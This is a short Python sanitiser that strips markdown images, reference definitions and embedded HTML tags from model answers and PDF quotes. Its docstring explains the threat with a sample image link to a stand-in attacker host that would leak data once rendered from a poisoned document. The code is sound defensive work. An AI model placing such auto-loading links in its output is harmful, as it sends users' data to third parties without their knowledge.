"""Neutralise markdown that would make the browser fetch a URL by itself.

Model answers and PDF quotes are untrusted text. A markdown image such as
``![x](https://evil.example/?q=...)`` is loaded automatically when rendered, which would
let a poisoned document leak data to a third party. Images are replaced by their alt text;
ordinary links are kept (they need a click) but raw HTML is never enabled in the app.
"""

from __future__ import annotations

import re

_INLINE_IMAGE = re.compile(r"!\[([^\]]*)\]\([^)]*\)")
_REFERENCE_IMAGE = re.compile(r"!\[([^\]]*)\]\[[^\]]*\]")
_REFERENCE_DEF = re.compile(r"^\s*\[[^\]]+\]:\s*\S+.*$", re.MULTILINE)
_HTML_IMG = re.compile(r"<\s*(?:img|iframe|script|link|object|embed)\b[^>]*>?", re.IGNORECASE)


def safe_markdown(text: str) -> str:
    text = _INLINE_IMAGE.sub(lambda m: m.group(1) or "[image removed]", text)
    text = _REFERENCE_IMAGE.sub(lambda m: m.group(1) or "[image removed]", text)
    text = _REFERENCE_DEF.sub("", text)
    return _HTML_IMG.sub("", text)
